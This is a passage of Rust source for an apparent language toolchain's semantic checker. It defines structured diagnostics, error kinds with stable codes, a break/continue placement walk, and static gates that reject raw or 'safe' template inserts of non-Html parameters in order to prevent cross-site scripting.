// ── Semantic analysis for METALOGOS ──────────────────────────────
// Validates declarations without execution. Reports errors and warnings.
// Phase 6+: Enforces opaque type constraints (Html, Query, Secret, etc.)
//
// Наряд №165: every diagnostic carries the AST `Span` of the offending
// node. The previous `Vec<String>` API was a flat list — diagnostics
// lost the position that наряд №121 already added to every AST node.
// `SpannedError` restores the link. Callers that previously iterated
// `result.errors.iter()` as `&String` now see `&SpannedError` and must
// read `.message` (or `.span` for LSP / programmatic consumers).

#![deny(clippy::wildcard_enum_match_arm)] // №532: the N-1 class lives in wildcard Value arms — new wildcards need an explicit allow + reason
use crate::ast::*;
use crate::audit::{audit_category_a, Severity};
use crate::builtins_classification::{classify, Reversibility, Role};
use crate::labels::{legacy_taint_label, Label};
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};

/// A diagnostic with the AST `Span` of the offending node.
///
/// `span` is the source position of the AST node that triggered the
/// diagnostic — never computed, always taken from the node via
/// `decl.span()` / `expr.span()`. If a node genuinely has no span
/// (synthetic nodes, programmatic constructions), `Span::unknown()`
/// (all-zero) is used and consumers should treat `start_line == 0` as
/// "no position available".
#[derive(Debug, Clone)]
pub struct SpannedError {
    pub message: String,
    pub span: Span,
    /// Наряд №523: the structured KIND of the finding — set at the
    /// construction site, never derived from the message text. The
    /// run/serve blocking gates classify by this enum (ONE place,
    /// `is_exempt_from_blocking`), never by substring. (The compile path
    /// blocks in the bytecode compiler itself — №479 coded errors — and
    /// never consults this enum.)
    pub kind: SemanticErrorKind,
}

/// Наряд №523: the structured kinds of semantic findings. The blocking
/// gates in the run/serve paths exempt ONLY the kinds listed in
/// `is_exempt_from_blocking` — the ONE explicit place. The previous
/// substring filters (`contains("distill_to")`, `contains("[DENY_")`)
/// are gone: a message-substring filter is a liar-class mechanism (the
/// audit 30.09 N-1 lesson — "a semantic error cannot be a value").
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SemanticErrorKind {
    /// UNDEFINED_FUNCTION — the called name is not a builtin, pattern,
    /// or learnable known to the semantic pass (`check_expr_calls`).
    /// With the №523 static import merge the pass sees every imported
    /// symbol, so this kind now blocks like everything else; the kind
    /// stays named so the gate's exemption list can be explicit and
    /// future kinds can be classified without new plumbing.
    UndefinedFunction,
    /// №799 (T2, gh#1488): the called name IS defined — it is a parked
    /// builtin (the C3 (a) tier, №796) whose row does not compile into
    /// THIS build. The refusal carries `[BUILTIN_PARKED]`, the feature
    /// and the parking basis (`builtins::parked::refusal_message`);
    /// blocks the run/serve gates like every semantic finding (the
    /// exemption list stays empty).
    BuiltinParked,
    /// №799 (T2, gh#1488): the called builtin's tier is `experimental`
    /// — a WARNING, never an error. The finding is pushed into the
    /// errors vec with this kind and check_program partitions it into
    /// `warnings` at the tail (the ONE place) — the blocking gates never
    /// see it, `mlog check` stays exit-0, and the warning prints with
    /// the `[BUILTIN_EXPERIMENTAL]` class prefix.
    BuiltinExperimental,
    /// №1032 (ZG-1, gh#2137): USER_CLEARANCE_INVALID — the loud word
    /// validation of the user-label vocabulary and the policy matrix
    /// (duplicate label, undeclared label word, unknown sink name).
    UserClearance,
    /// №801 (gh#1548, the gateway G2): MCP_POLICY_INVALID — an mcp_policy
    /// entry that cannot be a class: an unknown Label-annotation word
    /// (the label must parse per ADR-0154 §3) or a bare (non-`upstream.`)
    /// tool name (the local-tool namespace policy compiles from the
    /// body, №394). Blocks like every semantic finding.
    McpPolicyInvalid,
    /// №581 (the audit d63cc1d X-1, release-block): RESPOND_NOT_TERMINAL —
    /// a bare `respond*`/`respond_html*` call (an ExprStmt, no enclosing
    /// `return`) sits in a NON-terminal position of a route body (not the
    /// route tail, not the tail chain of a final if/match branch). On the
    /// tree-walking serve lane such a call answers IMMEDIATELY from any
    /// block (the HttpResponse-as-Return propagation), while the VM
    /// compiles it with `Instruction::Pop` — the guard pattern
    /// `if is_admin(...) == false { respond("403", ...) }` silently falls
    /// through to the protected code on the VM backend. Blocks run/serve
    /// on BOTH backends (fail-closed); the migration is one word:
    /// `return respond(...)`.
    RespondNotTerminal,
    /// №600 (the audit 25b375e Y-1, High, release-block): RESPOND_SWALLOWED —
    /// a bare `respond*` call carried by a statement NESTED under a
    /// top-level block-form `if/else` branch (depth ≥ 2). The serve lane's
    /// per-statement walk of a top-level `IfElseBlock` branch discards the
    /// value of every NESTED statement, so the response never reaches the
    /// route on EITHER backend and the branch continues — the guard
    /// `if is_admin(...) == false { respond("403") }` inside another
    /// block-if silently falls through to the protected code. №584 lowered
    /// the whole early-answer surface at once and this form lost the
    /// fail-closed refusal it had under №581 — the regression is closed
    /// fail-closed again: the finding is a BLOCKING error (run/serve), the
    /// migration is one word — `return respond(...)`, the same shape the
    /// current advisory already recommends. The precise surface enum lives
    /// in `RespondPosition` (the SSOT predicate shared with the №584
    /// lowering); the depth-≥2 semantics question itself (an early answer
    /// everywhere vs the error forever) is a separate owner gate (№603).
    RespondSwallowed,
    /// №802 (gh#1549, волна 65, the C6 R-b 2 static check): UNCHECKED_RESULT —
    /// the `.value` of a try-result (the ADR-0198 `Result<T>` — the
    /// ADR-0142 `Struct{ok, value, error}`) is read outside a branch
    /// where `.ok` was PROVEN (`if r.ok { … }`, the early-exit
    /// `r.ok == false { return … }`, the short-circuit `r.ok and …`).
    /// The failed try's value is Unit — the read is the runtime
    /// refusal shifted left to check/startup time on BOTH backends.
    /// The sanctioned escape: `// allow(unchecked_result): <reason>`
    /// (a bare allow without the reason is NOT a suppression).
    UncheckedResult,
    /// №802: UNCHECKED_OPTION — a `T|Unit` value (the ADR-0198
    /// `Option<T>`; the union spelling carries a Unit arm —
    /// `query_scalar`'s `Float|String|Unit`, the declared `-> T|Unit`
    /// rows) is used where `T` is required: the arithmetic/ordering
    /// operands, the `each` iterable, the string-key index, the
    /// declared precise parameters. `to_string` is the sanctioned
    /// total projection. The escape: `// allow(unchecked_option): <reason>`.
    UncheckedOption,
    /// №617 (ledger gh#967 §3): UNDEFINED_VARIABLE — a bare `Ident` read
    /// (or an assignment target) that the variable-scope walk cannot
    /// resolve against the TW scope model (pattern params + entity
    /// globals + `let` bindings + `each` loop variables — the flat,
    /// never-popped env of `eval_statements_cf`). The message is the TW
    /// runtime лекало verbatim (execution.rs: "undefined variable: {n}")
    /// and the stable code is the runtime origin's code — the static
    /// refusal fires earlier (run/check/serve startup) on BOTH backends,
    /// the runtime stays the backstop for the conditionally-bound cases
    /// the flat walk cannot prove.
    UndefinedVariable,
    /// №617 (ledger gh#967 §3): OPAQUE_CONCAT — a `+` (concatenation)
    /// operand carries a DECLARED opaque type (Html/Query/Secret/
    /// Encrypted/Hash/Session — the entity/param/let-chain fact). The
    /// static twin of the runtime guard (execution.rs eval_binop:
    /// "cannot concatenate opaque type …") — the same refusal shifted
    /// left to check/startup time. No stable code: the runtime origin
    /// refuses with a plain message, no code exists there — none is
    /// invented here (the honest-gap rule).
    OpaqueConcat,
    /// Every other semantic finding — blocks run/serve unconditionally.
    Other,
    /// №662 (ADR-0188 option (б), the owner's verdict gh#1123): the
    /// IMPLICIT String→opaque coercion at an assignment/argument position —
    /// a String-shaped value (a literal, a `+` chain) flows into a target
    /// declared with an opaque type (Html/…) where the runtime coercion
    /// used to be silent (№114). The late failure was the SECURITY
    /// exposure (an injection-shaped value reaches the page); the explicit
    /// path (an Html producer — render()) stays legal. No stable code: the
    /// runtime origin has none (the honest-gap rule, the OpaqueConcat
    /// posture).
    ImplicitOpaqueCoercion,
    /// №662 (ADR-0188 option (б), the owner's verdict gh#1123): a
    /// `render("Name", …)` whose statically-resolvable name is absent
    /// from the program's template declarations (the №250 registration
    /// set — the same names the compiler registers). The late failure was
    /// the request-time 500; the static refusal shifts it left. Dynamic
    /// (non-literal, non-ident) names stay the runtime's backstop. No
    /// stable code (the runtime origin has none).
    UnknownTemplate,
    /// №673 (gh#1200, В41): BREAK_OUTSIDE_LOOP — a break/continue (а)
    /// outside any loop (№658-b) or (б) crossing a value-channel boundary
    /// (an arm body of a match/if-as-value, №658-a). Both were the
    /// «молча неверные» class-4 entries (№653): the TW refused at RUNTIME,
    /// the VM silently absorbed the signal (or compiled the statement to
    /// nothing). №673 refuses BEFORE execution on BOTH backends through
    /// the shared semantic contour (check_program + compile_program); the
    /// runtime mirrors stay untouched as backstops. The stable code is
    /// CODE_BREAK_OUTSIDE_LOOP (the №523 first-stamp shape).
    BreakOutsideLoop,
    /// №685 (gh#1252, В44 — the S-1 audit): RAW_INSERT_NOT_HTML — a
    /// template parameter used in the RAW insert `{{{ param }}}` is
    /// declared with a non-Html type. The N9 raw form (gh#1219) landed
    /// the value VERBATIM in the page while every layer answered
    /// «sanitized» — the XSS scenario passed check/run/serve silently.
    /// The gate refuses at START on BOTH backends (check_program +
    /// compile_program, the №673 contour shape); the stable code is
    /// CODE_RAW_INSERT_NOT_HTML (the №523 stamp, the №385/ADR-0169
    /// classification — added, nothing renamed).
    RawInsertNotHtml,
    /// №695 (gh#1274, В46 — ADR-0188 phase 2): SAFE_PIPE_NOT_HTML — a
    /// template parameter used in the safe stage `{{ param | safe }}` is
    /// declared with a non-Html type. The safe stage inserts the value
    /// RAW (the escape-exempt), so the same S-1 logic as №685 applies:
    /// the raw slot must carry an explicitly produced Html value, and
    /// the declaration must be honest about the type. The gate refuses
    /// at START on BOTH backends (check_program + compile_program, the
    /// №673 contour shape); the stable code is CODE_SAFE_PIPE_NOT_HTML
    /// (the №385/ADR-0169 classification — added, nothing renamed).
    SafePipeNotHtml,
    /// №695: UNSAFE_PIPE_FORM — a pipe tag the v1 grammar does not
    /// recognize (an unknown stage, multiple pipes, a pipe in the raw
    /// triple-brace form, an expr that is not a declared param). The N9
    /// refusal (gh#1219) narrows to exactly these forms and shifts left
    /// to the semantic gate on BOTH backends (the registration refusal
    /// stays as the runtime backstop). No stable code — the v1 grammar
    /// names no origin for the class (the honest gap stays unstamped).
    UnsafePipeForm,
}

impl SemanticErrorKind {
    /// Наряд №523: the stable №479 diagnostic code for this kind, when one
    /// exists. The blocking gate prefixes its refusal with the FIRST
    /// blocking finding's code so machine consumers (the №465 diff-fuzzer's
    /// class signature, log scrapers) read the CODE, not the prose.
    /// Kinds without a code return None — no invented codes (the honest
    /// gap stays unstamped until an origin site owns one).
    pub fn stable_code(self) -> Option<&'static str> {
        match self {
            SemanticErrorKind::UndefinedFunction => {
                Some(crate::interpreter::values::CODE_UNDEFINED_FUNCTION)
            }
            SemanticErrorKind::RespondNotTerminal => Some(CODE_RESPOND_NOT_TERMINAL),
            SemanticErrorKind::RespondSwallowed => Some(CODE_RESPOND_SWALLOWED),
            SemanticErrorKind::UncheckedResult => Some(CODE_UNCHECKED_RESULT),
            SemanticErrorKind::UncheckedOption => Some(CODE_UNCHECKED_OPTION),
            SemanticErrorKind::UndefinedVariable => {
                Some(crate::interpreter::values::CODE_UNDEFINED_VARIABLE)
            }
            SemanticErrorKind::OpaqueConcat => None,
            SemanticErrorKind::ImplicitOpaqueCoercion => None,
            SemanticErrorKind::UnknownTemplate => None,
            SemanticErrorKind::BreakOutsideLoop => Some(CODE_BREAK_OUTSIDE_LOOP),
            SemanticErrorKind::RawInsertNotHtml => Some(CODE_RAW_INSERT_NOT_HTML),
            SemanticErrorKind::SafePipeNotHtml => Some(CODE_SAFE_PIPE_NOT_HTML),
            SemanticErrorKind::UnsafePipeForm => None,
            SemanticErrorKind::BuiltinParked => Some(CODE_BUILTIN_PARKED),
            SemanticErrorKind::McpPolicyInvalid => Some(CODE_MCP_POLICY_INVALID),
            SemanticErrorKind::UserClearance => Some(CODE_USER_CLEARANCE),
            SemanticErrorKind::BuiltinExperimental => Some(CODE_BUILTIN_EXPERIMENTAL),
            SemanticErrorKind::Other => None,
        }
    }
}

// №799 (T2, gh#1488): the parked refusal's stable code — the SAME
// constant the coded errors use (values.rs), so the check gate, the run
// gate's position-0 stamp, the VM compile origin and the try-branching
// mechanics all name one class.
use crate::interpreter::values::CODE_BUILTIN_PARKED;
/// №799: the experimental-tier WARNING class — a check-lane warning
/// (never an error; the exit-0 semantics), printed by `mlog check` and
/// partitioned out of the blocking path (see check_program's tail).
pub const CODE_BUILTIN_EXPERIMENTAL: &str = "BUILTIN_EXPERIMENTAL";
/// №801 (gh#1548, the gateway G2): the mcp_policy entry is not a legal
/// class — an unknown Label-annotation word or a bare (local-namespace)
/// tool name.
pub const CODE_MCP_POLICY_INVALID: &str = "MCP_POLICY";

/// Наряд №523: the ONE explicit exemption list for the run/serve
/// blocking gates. EVERY `check_program` error blocks by default; a kind
/// is exempt only if listed here — by enum, never by message substring.
///
/// Current exemptions: NONE. The №523 static import merge (the gate
/// resolves imports before checking) removed the only historical reason
/// to exempt a class — the false-positive "undefined function" on
/// symbols that the interpreter resolves from imported modules at
/// runtime. The function stays as the single named place: a future
/// exemption must land HERE, visibly, with its rationale — not as a
/// new substring filter at a call site.
pub fn is_exempt_from_blocking(kind: SemanticErrorKind) -> bool {
    let _ = kind; // the explicit list is empty today (see the doc comment)
    false
}

/// Наряд №523: one formatting rule for the blocking gates' per-finding
/// lines — the semantic message, plus the 1-indexed line when the span
/// is known (line 0 is the historical `at_line(0)` unknown-span
/// fallback; "(line 0)" would be a lie of its own).
pub fn format_blocking_line(err: &SpannedError) -> String {
    if err.span.start_line > 0 {
        format!("{} (line {})", err.message, err.span.start_line)
    } else {
        err.message.clone()
    }
}

// ── №673 (gh#1200, В41): BREAK_OUTSIDE_LOOP — the semantic gate ─────────
//
// The R-2 audit of the revision `7c3456b` (v0.30.1) recorded TWO «молча
// неверные» break/continue edges (the class-4 dictionary №653):
//
//   • №658-b — a bare break/continue OUTSIDE any loop: the TW refused at
//     RUNTIME («break/continue used outside of a loop»), the VM compiled
//     the statement to NOTHING and continued (the audit's import_batch
//     shape: `break` on the error path instead of `return`, and the code
//     after it ran);
//   • №658-a — a break/continue crossing the VALUE channel (an arm body
//     of a match/if-as-value): the TW refused at RUNTIME (the
//     eval_statements boundary cannot carry a control signal), the VM
//     silently ABSORBED the signal and ran the loop to its condition.
//
// №673 repairs both at the SEMANTIC level (the audit's recommendation —
// not a runtime mechanism): the refusal fires BEFORE execution on BOTH
// backends. The walker below is the ONE shared implementation, wired into
// BOTH production gates — `check_program` (the TW run/serve path) and
// `compile_program` (the VM compile→run path). The loop-context model:
//
//   • loop bodies (each/each-with-index/while) OPEN the loop context;
//   • statement-position branches (if/else-if/else, if-then, match arms)
//     PRESERVE it — a break nested through if/match stays legal (the
//     №658 contract the norms S-BLK-011/012 pin, unchanged);
//   • VALUE-CHANNEL bodies (BlockIfElse / MatchExpr arm statements — any
//     expression-position body) FORBID break/continue outright: the
//     control signal cannot cross the value channel (the TW's own
//     runtime rule, now static);
//   • a loop inside a value-channel arm re-opens the legal loop context
//     for its own body (the boundary the signal must reach is that loop).
//
// `Statement::Break/Continue` carry no span (the AST unit variants), so
// the finding names the PLACE the honest way — the enclosing declaration
// (pattern/tool/route/hook/on_deny/test) — and the line stays the
// unknown-span fallback (format_blocking_line omits it; the CODE is what
// machine consumers read, №479).

/// The №673 context walk over one statement list. `in_loop` — a loop body
/// encloses this position; `in_value` — a value-channel arm body encloses
/// it. `place` — the human-readable enclosing-declaration name for the
/// message.
fn break_walk_stmts(
    stmts: &[Statement],
    in_loop: bool,
    in_value: bool,
    place: &str,
    errors: &mut Vec<SpannedError>,
) {
    for stmt in stmts {
        match stmt {
            Statement::Break | Statement::Continue => {
                let word = if matches!(stmt, Statement::Break) {
                    "break"
                } else {
                    "continue"
                };
                if in_value {
                    // №658-a: the signal crosses the value channel.
                    errors.push(
                        SpannedError::at_line(
                            format!(
                                "{} crosses the value channel (an arm body of a match/if-as-value) in {}: \
                                 control signals cannot leave the value channel — keep the break/continue \
                                 in the loop body (№658-a, REPAIRED by №673)",
                                word, place
                            ),
                            0,
                        )
                        .with_kind(SemanticErrorKind::BreakOutsideLoop),
                    );
                } else if !in_loop {
                    // №658-b: no enclosing loop to exit or skip.
                    errors.push(
                        SpannedError::at_line(
                            format!(
                                "{} outside any loop in {}: there is no enclosing each/while to exit \
                                 or skip — use return (№658-b, REPAIRED by №673)",
                                word, place
                            ),
                            0,
                        )
                        .with_kind(SemanticErrorKind::BreakOutsideLoop),
                    );
                }
            }
            Statement::Each { iterable, body, .. } => {
                break_walk_expr(iterable, in_loop, place, errors);
                break_walk_stmts(body, true, false, place, errors);
            }
            Statement::EachWithIndex { iterable, body, .. } => {
                break_walk_expr(iterable, in_loop, place, errors);
                break_walk_stmts(body, true, false, place, errors);
            }
            Statement::While {
                condition, body, ..
            } => {
                break_walk_expr(condition, in_loop, place, errors);
                break_walk_stmts(body, true, false, place, errors);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                break_walk_expr(condition, in_loop, place, errors);
                break_walk_stmts(then_body, in_loop, in_value, place, errors);
                for (cond, body) in else_ifs {
                    break_walk_expr(cond, in_loop, place, errors);
                    break_walk_stmts(body, in_loop, in_value, place, errors);
                }
                if let Some(eb) = else_body {
                    break_walk_stmts(eb, in_loop, in_value, place, errors);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                break_walk_expr(condition, in_loop, place, errors);
                break_walk_stmts(body, in_loop, in_value, place, errors);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                break_walk_expr(scrutinee, in_loop, place, errors);
                for arm in arms {
                    break_walk_stmts(arm.body(), in_loop, in_value, place, errors);
                }
                if let Some(eb) = else_body {
                    break_walk_stmts(eb, in_loop, in_value, place, errors);
                }
            }
            Statement::LetBinding { value, .. } => {
                break_walk_expr(value, in_loop, place, errors);
            }
            Statement::Assign { value, .. } => {
                break_walk_expr(value, in_loop, place, errors);
            }
            Statement::Return { value, .. } => {
                break_walk_expr(value, in_loop, place, errors);
            }
            Statement::ExprStmt { expr, .. } => {
                break_walk_expr(expr, in_loop, place, errors);
            }
            Statement::Memorize(m) => {
                break_walk_expr(&m.value, in_loop, place, errors);
            }
            Statement::Forget(f) => {
                break_walk_expr(&f.query, in_loop, place, errors);
            }
            Statement::Relate(r) => {
                break_walk_expr(&r.from, in_loop, place, errors);
                break_walk_expr(&r.to, in_loop, place, errors);
            }
        }
    }
}

/// The №673 expression walk: value-channel arm bodies (BlockIfElse /
/// MatchExpr) are entered with `in_value = true`; every other variant
/// recurses into its sub-expressions with the context unchanged. The
/// break/continue themselves are STATEMENTS — an expression can carry one
/// only through a value-channel arm body.
fn break_walk_expr(expr: &Expr, in_loop: bool, place: &str, errors: &mut Vec<SpannedError>) {
    match expr {
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            break_walk_expr(condition, in_loop, place, errors);
            break_walk_stmts(then_body, in_loop, true, place, errors);
            for (cond, body) in else_ifs {
                break_walk_expr(cond, in_loop, place, errors);
                break_walk_stmts(body, in_loop, true, place, errors);
            }
            if let Some(eb) = else_body {
                break_walk_stmts(eb, in_loop, true, place, errors);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            break_walk_expr(scrutinee, in_loop, place, errors);
            for arm in arms {
                break_walk_stmts(arm.body(), in_loop, true, place, errors);
            }
            if let Some(eb) = else_body {
                break_walk_stmts(eb, in_loop, true, place, errors);
            }
        }
        Expr::FieldAccess { object, .. } => {
            break_walk_expr(object, in_loop, place, errors);
        }
        Expr::FnCall { args, .. } => {
            for a in args {
                break_walk_expr(a, in_loop, place, errors);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                break_walk_expr(a, in_loop, place, errors);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            break_walk_expr(left, in_loop, place, errors);
            break_walk_expr(right, in_loop, place, errors);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            break_walk_expr(condition, in_loop, place, errors);
            break_walk_expr(then_branch, in_loop, place, errors);
            break_walk_expr(else_branch, in_loop, place, errors);
        }
        Expr::List { items, .. } => {
            for it in items {
                break_walk_expr(it, in_loop, place, errors);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            break_walk_expr(object, in_loop, place, errors);
            break_walk_expr(index, in_loop, place, errors);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                break_walk_expr(v, in_loop, place, errors);
            }
        }
        Expr::Try { expr, .. } => {
            break_walk_expr(expr, in_loop, place, errors);
        }
        Expr::ProvBind { inner, .. } => {
            break_walk_expr(inner, in_loop, place, errors);
        }
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. }
        | Expr::HandleSource { .. } => {}
    }
}

/// №673: the BREAK_OUTSIDE_LOOP violations over the whole program — every
/// executable statement body of every declaration kind that carries one
/// (pattern, tool method, server route, hook, on_deny handler, test).
/// The ONE shared implementation: called by `check_program` (the TW
/// run/serve gate) and by `compile_program` (the VM compile gate) — the
/// refusal is backend-independent by construction.
pub fn break_outside_loop_violations(declarations: &[Declaration]) -> Vec<SpannedError> {
    let mut errors: Vec<SpannedError> = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                let place = format!("pattern '{}'", p.name);
                break_walk_stmts(&p.body, false, false, &place, &mut errors);
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    let place = format!("tool '{}' method '{}'", t.name, m.name);
                    break_walk_stmts(&m.body, false, false, &place, &mut errors);
                }
            }
            Declaration::MlogServer(s) => {
                for r in &s.routes {
                    let place = format!("route '{}'", r.path);
                    break_walk_stmts(&r.body, false, false, &place, &mut errors);
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in s.ws_bodies() {
                    break_walk_stmts(body, false, false, "ws handler", &mut errors);
                }
            }
            Declaration::Hook(h) => {
                let place = format!("hook '{:?}'", h.phase);
                break_walk_stmts(&h.body, false, false, &place, &mut errors);
            }
            Declaration::OnDeny(d) => {
                let place = format!("on_deny('{}')", d.class);
                break_walk_stmts(&d.body, false, false, &place, &mut errors);
            }
            Declaration::Test(t) => {
                let place = format!("test '{}'", t.name);
                break_walk_stmts(&t.body, false, false, &place, &mut errors);
            }
            // №532: no wildcard arms — the declaration kinds WITHOUT an
            // executable statement body (templates, db/schema, entities,
            // flows, config declarations, ...) carry nothing to walk. A
            // NEW declaration kind must be classified here explicitly —
            // if it gains a statement body, the walker must see it.
            Declaration::Template(_)
            | Declaration::Db(_)
            | Declaration::Schema(_)
            | Declaration::SkillIndex(_)
            | Declaration::Memory(_)
            | Declaration::Import(_)
            | Declaration::EntityType(_)
            | Declaration::EntityRecord(_)
            | Declaration::EntitySimple(_)
            | Declaration::Rule(_)
            | Declaration::Memorize(_)
            | Declaration::Forget(_)
            | Declaration::Fluid(_)
            | Declaration::Adapt(_)
            | Declaration::Relate(_)
            | Declaration::Sandbox(_)
            | Declaration::Mutate(_)
            | Declaration::Eval(_)
            | Declaration::LearnablePattern(_)
            | Declaration::Flow(_)
            | Declaration::Conversation(_)
            | Declaration::LlmConfig(_)
            | Declaration::ContextBudget(_)
            | Declaration::TypeAlias(_)
            | Declaration::Reflex(_)
            | Declaration::ReflexSeq(_)
            | Declaration::ReflexGen(_)
            | Declaration::Vision(_)
            | Declaration::Profile(_)
            | Declaration::McpPolicy(_)
            | Declaration::Origin(_)
            // №947 (ADR-0223): the spec declaration carries no statements.
            // №1032 (ZG-1): the label vocabulary and the policy matrix
            // carry no statements either.
            // №1120: the typed shadow declaration carries NO statement
            // body (the typed source is the whole contract) — nothing to
            // walk; classified here explicitly per the №532 ledger.
            | Declaration::Spec(_)
            | Declaration::Label(_)
            | Declaration::Policy(_)
            | Declaration::Shadow(_)
            | Declaration::Gate(_) => {}
        }
    }
    errors
}

/// №685 (gh#1252, В44 — the S-1 audit): the RAW_INSERT_NOT_HTML
/// violations over the whole program — every template declaration whose
/// body uses a parameter in the RAW insert `{{{ param }}}` while the
/// parameter is NOT declared `Html`.
///
/// THE WHY: the N9 raw form (gh#1219) lands the value VERBATIM in the
/// page. The «safe-by-construction» claim assumed Html-typed raw
/// parameters, but nothing ENFORCED it — the audit's XSS scenario
/// (`template Comment(author: String, text: String) { … {{{ text }}} … }`
/// fed from `json_body()`) passed check/run/serve silently, because
/// every static layer answered «sanitized» at the render boundary. The
/// gate makes the assumption a FACT: after it, a raw value can only
/// come from an explicit Html producer — already escaped (ADR-0188 (б)).
///
/// The ONE shared implementation: called by `check_program` (the TW
/// run/serve gate) and by `compile_program` (the VM compile gate — the
/// №673 contour shape). The scan reuses THE tokenizer that renders
/// (`template_scan::raw_param_positions`, the UNGATED home — render()
/// is an ungated builtin) — a second parser would drift from the
/// render-time behavior, and the drift is exactly how S-1 happened.
/// Alias-resolved parameter types (the №119 map) — a
/// `type Body = Html` alias is honest Html.
pub fn raw_insert_not_html_violations(declarations: &[Declaration]) -> Vec<SpannedError> {
    let mut errors: Vec<SpannedError> = Vec::new();
    let (type_alias_map, _) = build_type_alias_map(declarations);
    for decl in declarations {
        let Declaration::Template(t) = decl else {
            continue;
        };
        // The per-(template, param) dedup: the same raw parameter may
        // appear many times in the body — ONE refusal names it once.
        let mut seen: HashSet<usize> = HashSet::new();
        let param_names: Vec<String> = t.params.iter().map(|p| p.name.clone()).collect();
        for idx in crate::template_scan::raw_param_positions(&t.body, &param_names) {
            if !seen.insert(idx) {
                continue;
            }
            let prm = &t.params[idx];
            let resolved = type_alias_map
                .get(&prm.type_name)
                .map(|s| s.as_str())
                .unwrap_or(&prm.type_name);
            if resolved != "Html" {
                // The literal brace forms are built by repetition — the
                // format! escaping of nested braces is exactly the kind
                // of noise a security message does not need.
                let raw_form = format!("{} {} {}", "{".repeat(3), prm.name, "}".repeat(3));
                let esc_form = format!("{} {} {}", "{".repeat(2), prm.name, "}".repeat(2));
                errors.push(
                    SpannedError::at(
                        format!(
                            "template '{}': parameter '{}' is used in the raw insert {} but is declared '{}' — \
                             raw-insert parameters must be Html (declare the parameter Html and build the value \
                             with an explicit Html producer, or use the escaped '{}' form) \
                             (S-1, REPAIRED by №685)",
                            t.name, prm.name, raw_form, prm.type_name, esc_form
                        ),
                        t.span.clone(),
                    )
                    .with_kind(SemanticErrorKind::RawInsertNotHtml),
                );
            }
        }
    }
    errors
}

/// №695 (gh#1274, В46 — ADR-0188 phase 2): the safe-stage violations
/// over the whole program, TWO classes in ONE scan (the shared
/// `template_scan::pipe_scan` — the ONE tokenizer, no second parser):
///
///   • SAFE_PIPE_NOT_HTML — a template parameter used in the recognized
///     safe stage `{{ param | safe }}` is declared with a non-Html
///     type. The safe stage inserts the value RAW (the escape-exempt),
///     so the same S-1 logic as №685 applies — the raw slot must carry
///     an explicitly produced Html value, and the declaration must be
///     honest about the type.
///   • UNSAFE_PIPE_FORM — a pipe tag the v1 grammar does not recognize
///     (an unknown stage, multiple pipes, a pipe in the raw triple-brace
///     form, an expr that is not a declared param). The N9 refusal
///     (gh#1219) narrows to exactly these forms and shifts left here;
///     the registration refusal stays as the runtime backstop.
///
/// THE WHY: the safe stage is the escape-exempt — the one form where a
/// String value would land VERBATIM in the page by design. The check-time
/// Html typing is what makes that design honest (the ADR-0188 phase-2
/// verdict): after the gate, a raw landing in a safe slot can only come
/// from a declared-Html parameter fed by an explicit Html producer.
///
/// The ONE shared implementation: called by `check_program` (the TW
/// run/serve gate) and by `compile_program` (the VM compile gate — the
/// №673 contour shape). Alias-resolved parameter types (the №119 map) —
/// a `type Body = Html` alias is honest Html.
pub fn safe_pipe_violations(declarations: &[Declaration]) -> Vec<SpannedError> {
    let mut errors: Vec<SpannedError> = Vec::new();
    let (type_alias_map, _) = build_type_alias_map(declarations);
    for decl in declarations {
        let Declaration::Template(t) = decl else {
            continue;
        };
        // The per-(template, param) dedup for the safe class — the same
        // parameter may appear in several safe slots; ONE refusal names
        // it once. The unsupported forms name each distinct tag once.
        let mut seen_safe: HashSet<usize> = HashSet::new();
        let mut seen_unsupported: HashSet<String> = HashSet::new();
        let param_names: Vec<String> = t.params.iter().map(|p| p.name.clone()).collect();
        let (safe_idx, unsupported) = crate::template_scan::pipe_scan(&t.body, &param_names);
        for idx in safe_idx {
            if !seen_safe.insert(idx) {
                continue;
            }
            let prm = &t.params[idx];
            let resolved = type_alias_map
                .get(&prm.type_name)
                .map(|s| s.as_str())
                .unwrap_or(&prm.type_name);
            if resolved != "Html" {
                let safe_form = format!("{} {} | safe {}", "{".repeat(2), prm.name, "}".repeat(2));
                errors.push(
                    SpannedError::at(
                        format!(
                            "template '{}': parameter '{}' is used in the safe insert {} but is declared '{}' — \
                             safe-insert parameters must be Html (declare the parameter Html and build the value \
                             with an explicit Html producer, or drop the stage — the escaped default) \
                             (№695, ADR-0188 phase 2)",
                            t.name, prm.name, safe_form, prm.type_name
                        ),
                        t.span.clone(),
                    )
                    .with_kind(SemanticErrorKind::SafePipeNotHtml),
                );
            }
        }
        for tag in unsupported {
            if !seen_unsupported.insert(tag.clone()) {
                continue;
            }
            errors.push(
                SpannedError::at(
                    format!(
                        "template '{}': the pipe tag '{{ {} }}' is not part of the v1 pipe grammar — \
                         the ONLY supported stage is '{{ param | safe }}' with the parameter declared Html \
                         (№695, ADR-0188 phase 2; the N9 refusal shifted left)",
                        t.name, tag
                    ),
                    t.span.clone(),
                )
                .with_kind(SemanticErrorKind::UnsafePipeForm),
            );
        }
    }
    errors
}

/// №897: one resolved import module — the declarations that LANDED in
/// the merged surface (post collision-filter, the same list the merged
/// check walked) plus the module's own source text (where its
/// allow-comments live).
#[derive(Debug, Clone)]
pub struct ImportModuleGroup {
    pub declarations: Vec<Declaration>,
    pub source: String,
    /// №954 (the audit 12.11 H-2): the `profile capability` declarations
    /// this module carries — the static merge SKIPS them (the runtime
